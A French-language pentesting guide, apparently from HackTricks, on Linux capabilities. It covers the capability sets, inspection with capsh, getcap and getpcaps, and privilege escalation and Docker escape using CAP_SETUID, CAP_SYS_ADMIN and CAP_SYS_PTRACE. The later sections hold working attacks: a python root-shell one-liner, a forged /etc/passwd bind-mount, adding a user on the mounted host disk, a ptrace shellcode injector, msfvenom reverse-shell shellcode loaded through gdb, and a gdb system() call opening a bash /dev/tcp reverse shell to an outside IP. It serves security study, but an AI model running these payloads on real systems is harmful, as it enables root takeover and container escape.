# <span class="translation-source-anchor" id="linux-capabilities"></span>Capacités Linux

{{#include ../../banners/hacktricks-training.md}}

Les capacités Linux divisent **les privilèges root en unités plus petites et distinctes**, permettant aux processus de disposer d’un sous-ensemble de privilèges. Cela réduit les risques en évitant d’accorder inutilement tous les privilèges root.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Le problème :

- Les utilisateurs ordinaires disposent d’autorisations limitées pour des opérations telles que l’ouverture de sockets bruts ou la liaison à des ports Internet inférieurs à 1024 ; les capacités permettent d’accorder uniquement l’autorisation nécessaire, plutôt que tous les privilèges root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Ensembles de capacités :

Linux expose ces ensembles de capacités par thread, et le noyau applique leurs restrictions lorsqu’un processus modifie ses identifiants d’utilisateur ou exécute un fichier.<sup>[[14]](#references)</sup>

1. **Hérité (CapInh)** :

   - **Objectif** : désigne les capacités susceptibles de contribuer à l’ensemble autorisé après `execve()`, lorsque le fichier exécuté possède des capacités de fichier héritables correspondantes.
   - **Fonctionnement** : l’ensemble héritable du thread est conservé lors de `execve()` ; à lui seul, il ne rend pas ces capacités effectives.
   - **Restrictions** : l’ajout d’une capacité à cet ensemble est soumis aux contraintes des ensembles autorisé et plafond.<sup>[[14]](#references)</sup>

2. **Effectif (CapEff)** :

   - **Objectif** : représente les capacités qu’un processus utilise réellement à un instant donné.
   - **Fonctionnement** : c’est l’ensemble des capacités que le noyau vérifie pour accorder l’autorisation d’effectuer diverses opérations. Pour les fichiers, cet ensemble peut être représenté par un indicateur précisant si les capacités autorisées du fichier doivent être considérées comme effectives.
   - **Importance** : l’ensemble effectif est essentiel pour les vérifications immédiates des privilèges ; il constitue l’ensemble actif des capacités utilisables par un processus.

3. **Autorisé (CapPrm)** :

   - **Objectif** : définit l’ensemble maximal des capacités qu’un processus peut posséder.
   - **Fonctionnement** : un processus peut faire passer une capacité de l’ensemble autorisé à son ensemble effectif, ce qui lui permet de l’utiliser. Il peut également supprimer des capacités de son ensemble autorisé.
   - **Limite** : si une capacité est supprimée de cet ensemble, elle ne peut généralement pas être rétablie sans exécuter un fichier qui l’accorde ou sans autre transition privilégiée.<sup>[[14]](#references)</sup>

4. **Plafond (CapBnd)** :

   - **Objectif** : limite les capacités qu’un processus peut obtenir d’un fichier lors de `execve()` et celles qu’il peut ajouter à son ensemble héritable.
   - **Fonctionnement** : cet ensemble est hérité lors de `fork()` et conservé lors de `execve()` ; des capacités peuvent en être supprimées si l’appelant possède `CAP_SETPCAP`.
   - **Cas d’utilisation** : supprimer de cet ensemble les capacités inutiles limite l’acquisition ultérieure de privilèges.<sup>[[14]](#references)</sup>

5. **Ambiant (CapAmb)** :
   - **Objectif** : permet à certaines capacités de rester autorisées et effectives lors de `execve()` d’un programme non privilégié.
   - **Fonctionnalité** : les capacités ambiantes sont ajoutées aux nouveaux ensembles autorisé et effectif lorsque le fichier exécuté n’est pas privilégié.
   - **Restrictions** : une capacité ne peut être ambiante que si elle figure à la fois dans les ensembles autorisé et héritable ; l’exécution d’un fichier set-user-ID/set-group-ID ou d’un fichier doté de capacités efface l’ensemble ambiant.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Capacités des processus et des binaires

### <span class="translation-source-anchor" id="processes-capabilities"></span>Capacités des processus

Pour consulter les capacités d’un processus en particulier, utilisez le fichier **status** du répertoire /proc. Comme il fournit davantage de détails, limitons-nous aux informations relatives aux capacités Linux.\
Notez que, pour tous les processus en cours d’exécution, les informations sur les capacités sont conservées par thread, tandis que les capacités des fichiers sont stockées dans les attributs étendus `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Vous trouverez les capacités définies dans /usr/include/linux/capability.h

Vous pouvez consulter les capacités du processus actuel avec `cat /proc/self/status` ou `capsh --print`, et celles des autres processus dans `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Cette commande devrait renvoyer cinq lignes de capacités sur la plupart des systèmes.<sup>[[15]](#references)</sup>

- CapInh = capacités héritées
- CapPrm = capacités autorisées
- CapEff = capacités effectives
- CapBnd = ensemble de délimitation
- CapAmb = ensemble de capacités ambiantes

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Ces nombres hexadécimaux sont incompréhensibles. À l’aide de l’utilitaire `capsh`, nous pouvons les décoder pour obtenir les noms des capacités.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Vérifions maintenant les **capacités** utilisées par `ping` :

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Bien que cela fonctionne, il existe une autre méthode plus simple. Pour consulter les capacités d’un processus en cours d’exécution, utilisez l’outil **getpcaps** , suivi de son identifiant de processus (PID) ; il accepte également une liste d’identifiants de processus.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Vérifions les capacités de `tcpdump` après avoir attribué au binaire `cap_net_admin` et `cap_net_raw` pour intercepter le trafic réseau (`tcpdump` s’exécute dans le processus 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Comme vous pouvez le constater, les capacités correspondent aux résultats obtenus avec les deux méthodes d’inspection d’un processus. L’outil `getpcaps` utilise libcap pour interroger les capacités d’un processus cible et les afficher sous forme de texte ; il accepte un ou plusieurs PID.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Capacités des binaires

Les binaires peuvent posséder des capacités de fichier qui sont appliquées lors de leur exécution. Par exemple, un binaire `ping` peut disposer de la capacité `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Vous pouvez **rechercher les binaires dotés de capacités** avec `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Abandonner des capacités avec capsh

Si nous supprimons `CAP_NET_RAW` de l’ensemble de capacités de limitation en vigueur, un programme qui a besoin de cette capacité ne devrait plus pouvoir l’utiliser.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Outre la sortie de _capsh_ lui-même, la commande _tcpdump_ devrait également générer une erreur.

> /bin/bash: /usr/sbin/tcpdump: Opération non permise

Cette erreur indique que `tcpdump` ne peut pas s’exécuter avec la capacité de fichier demandée après la suppression de `CAP_NET_RAW` de l’ensemble de capacités de limitation.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Supprimer des capacités

Vous pouvez supprimer les capacités d’un fichier avec `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Capacités utilisateur

Linux n’attribue pas directement de capacités de fichier à un utilisateur qui se connecte, mais le module PAM `pam_cap` peut définir des capacités héritables pour les sessions authentifiées à l’aide de `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Chaque entrée associe des noms ou des numéros de capacités séparés par des virgules à un ou plusieurs noms d’utilisateur.<sup>[[17]](#references)</sup>
Exemple de fichier :

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Capacités d’environnement

La compilation du programme suivant permet de **lancer un shell bash dans un environnement qui fournit des capacités**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Dans le **bash exécuté par le binaire ambiant compilé**, il est possible d’observer les **nouvelles capacités** (un utilisateur ordinaire n’aura aucune capacité dans la section « actuelle »).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Vous pouvez **uniquement ajouter des capacités présentes** à la fois dans les ensembles autorisé et héritable.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Binaires tenant compte des capacités / binaires non conscients des capacités

Un binaire non conscient des capacités est un programme doté de capacités de fichier qui n’utilise pas libcap pour les gérer. Si son bit effectif de fichier est activé, le noyau active les capacités autorisées du fichier dans l’ensemble effectif du processus ; l’exécution peut échouer si le processus n’a pas obtenu toutes les capacités autorisées.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Capacités des services

Un service système exécuté en tant que root peut conserver de vastes capacités, sauf si son environnement d’exécution les restreint. Dans une unité systemd, `User=` sélectionne l’utilisateur du service et `AmbientCapabilities=` ajoute les capacités nommées à l’ensemble ambiant du processus exécuté.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Capacités dans les conteneurs Docker

Docker démarre les conteneurs avec un ensemble de capacités par défaut, modifiable à l’aide de `--cap-add` et de `--cap-drop` ; un conteneur d’exemple peut être inspecté avec `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Élévation de privilèges / évasion de conteneur

Les capacités sont utiles lorsque vous **souhaitez restreindre vos propres processus après avoir effectué des opérations privilégiées** (par exemple, après avoir configuré chroot et effectué une liaison à un socket). Toutefois, elles peuvent être exploitées en leur passant des commandes ou des arguments malveillants, qui sont ensuite exécutés en tant que root.<sup>[[2]](#references)</sup>

Vous pouvez imposer des capacités de fichier à des programmes avec `setcap` et les consulter avec `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Pour le texte des capacités de fichier, `+ep` ajoute la capacité nommée aux ensembles effectif et autorisé ; `-` abaisse les indicateurs sélectionnés.<sup>[[21]](#references)</sup>

Pour repérer les programmes d’un système ou d’un dossier qui possèdent des capacités, utilisez `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Exemple d’exploitation

Dans l’exemple suivant, le binaire `/usr/bin/python2.6` est identifié comme vulnérable à une élévation de privilèges :

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Capacités** dont `tcpdump` a besoin pour **permettre à n’importe quel utilisateur d’intercepter des paquets** :

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Cas particulier d’un nom de capacité omis

Dans le format texte de libcap, si `getcap myelf` renvoie `myelf =ep`, cela signifie que **toutes les capacités** sont marquées comme effectives et autorisées, sous réserve de l’ensemble de capacités plafonnées du processus exécuté, de son espace de noms utilisateur et des autres restrictions liées à l’exécution. L’ensemble vide de capacités de fichier s’écrit `myelf =` (sans `e` ni `p`) ; il se distingue d’un fichier dépourvu d’attribut de capacité. Un fichier `=ep` ne modifie pas à lui seul l’UID du processus pour le faire passer à root, mais un programme capable d’utiliser `CAP_DAC_READ_SEARCH` ou `CAP_DAC_OVERRIDE` peut lire des fichiers auxquels son UID Unix ne lui donnerait autrement pas accès. Vérifiez le mode du fichier exécutable réel, l’espace de noms et les capacités effectives avant de considérer ses options d’entrée comme un moyen privilégié de lire des fichiers. Consultez le [format texte des capacités](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) et le [comportement des valeurs vides](https://man7.org/linux/man-pages/man8/getcap.8.html) de libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** est une capacité Linux extrêmement puissante, souvent assimilée à un niveau proche de root en raison de ses nombreux **privilèges administratifs**, comme le montage de périphériques ou la manipulation de fonctionnalités du noyau. Bien qu’indispensable aux conteneurs qui simulent des systèmes entiers, **`CAP_SYS_ADMIN` pose d’importants problèmes de sécurité**, en particulier dans les environnements conteneurisés, en raison des risques d’élévation de privilèges et de compromission du système. Par conséquent, son utilisation exige des évaluations de sécurité rigoureuses et une gestion prudente, en privilégiant fortement la suppression de cette capacité dans les conteneurs dédiés à des applications, afin de respecter le **principe du moindre privilège** et de réduire la surface d’attaque.<sup>[[14]](#references)</sup>

Pour les changements d’espace de noms, le périmètre compte : `setns()` vérifie `CAP_SYS_ADMIN` par rapport à l’espace de noms utilisateur qui possède la cible. Entrer dans un espace de noms de montage nécessite également `CAP_SYS_CHROOT` dans l’espace de noms utilisateur de l’appelant. Une capacité détenue uniquement dans un espace de noms utilisateur privé remappé ne permet donc pas d’entrer arbitrairement dans les espaces de noms initiaux de l’hôte.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Avec Python, vous pouvez monter un fichier _passwd_ modifié par-dessus le véritable fichier _passwd_ :

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Enfin, **montez** le fichier `passwd` modifié sur `/etc/passwd` :

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Vous pourrez alors **utiliser `su` pour devenir root** avec le mot de passe « password ».

**Exemple avec un environnement (évasion d’un conteneur Docker)**

Vous pouvez vérifier les capacités activées dans le conteneur Docker à l’aide de :

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Dans la sortie précédente, vous pouvez voir que la capacité SYS_ADMIN est activée.<sup>[[14]](#references)</sup>

- **Montage**

Avec des accès appropriés aux périphériques et aux espaces de noms, cela peut permettre à un conteneur Docker de **monter un disque hôte et d'en consulter le contenu**. Le nœud de périphérique doit représenter un véritable périphérique hôte, le groupe de contrôle des périphériques doit l'autoriser, et le montage d'un système de fichiers sur périphérique bloc nécessite `CAP_SYS_ADMIN` dans l'espace de noms utilisateur initial.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Accès complet**

Avec la méthode précédente, nous avons réussi à accéder à un disque hôte.\
Si l'hôte exécute un serveur **ssh** , vous pourriez **créer un utilisateur sur le disque monté** et y accéder via SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Les lectures et écritures directes dans `/mnt/host` constituent déjà un accès au système de fichiers de l'hôte. Le `chroot` final est seulement une commodité de chemin d'accès et nécessite en outre `CAP_SYS_CHROOT` ; ce n'est pas l'étape qui permet l'évasion.

## CAP_SYS_PTRACE

Avec `CAP_SYS_PTRACE`, un processus peut suivre et inspecter d'autres processus visibles dans son espace de noms PID. Pour cibler des processus de l'hôte depuis un conteneur Docker, partagez l'espace de noms PID de l'hôte avec `--pid=host` (ou rejoignez un espace de noms contenant la cible).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** permet d'utiliser les fonctions de débogage et de traçage des appels système fournies par `ptrace(2)`, ainsi que les appels d'attachement intermémoire tels que `process_vm_readv(2)` et `process_vm_writev(2)`. Bien que puissante à des fins de diagnostic et de surveillance, si `CAP_SYS_PTRACE` est activée sans mesures restrictives telles qu'un filtre seccomp sur `ptrace(2)`, elle peut considérablement compromettre la sécurité du système. En particulier, elle peut être exploitée pour contourner d'autres restrictions de sécurité, notamment celles imposées par seccomp, comme le montrent des [preuves de concept (PoC) telles que celle-ci](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Exemple avec un binaire (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Exemple avec un binaire (gdb)**

`gdb` avec la capacité `ptrace` :

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Une capacité attribuée à un débogueur n'est qu'une piste à examiner. Vérifiez si le processus courant peut exécuter ce fichier précis (y compris les permissions du groupe et les ACL), si `CAP_SYS_PTRACE` est effective après l'exécution, et si une cible disposant de privilèges supérieurs est visible et accessible dans le même espace de noms PID. `no_new_privs`, un montage `nosuid`, l'ensemble des capacités autorisées, Yama, seccomp ou un LSM peuvent changer le résultat. Consultez [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) et la [documentation Yama du noyau](https://docs.kernel.org/admin-guide/LSM/Yama.html). Énumérez les métadonnées des fichiers et des processus sans vous attacher à une cible.

Créer un shellcode avec msfvenom pour l'injecter en mémoire via gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Déboguer un processus root avec gdb et copier-coller les lignes gdb générées précédemment :

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Exemple avec l'environnement (évasion de Docker) – un autre abus de gdb**

Si **GDB** est installé (ou si vous pouvez l'installer, par exemple avec `apk add gdb` ou `apt install gdb`), vous pouvez **déboguer un processus hôte visible** et lui faire appeler la fonction `system`. Cela nécessite que `CAP_SYS_PTRACE` soit effective dans l'espace de noms utilisateur de la cible et que les PID de l'hôte soient visibles ; cela ne nécessite **pas** `CAP_SYS_ADMIN`. Yama, l'état non vidable, seccomp et les règles LSM peuvent néanmoins bloquer l'attachement.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Vous ne pourrez pas voir la sortie de la commande exécutée, mais elle sera exécutée par ce processus (vous obtiendrez donc un shell inversé).

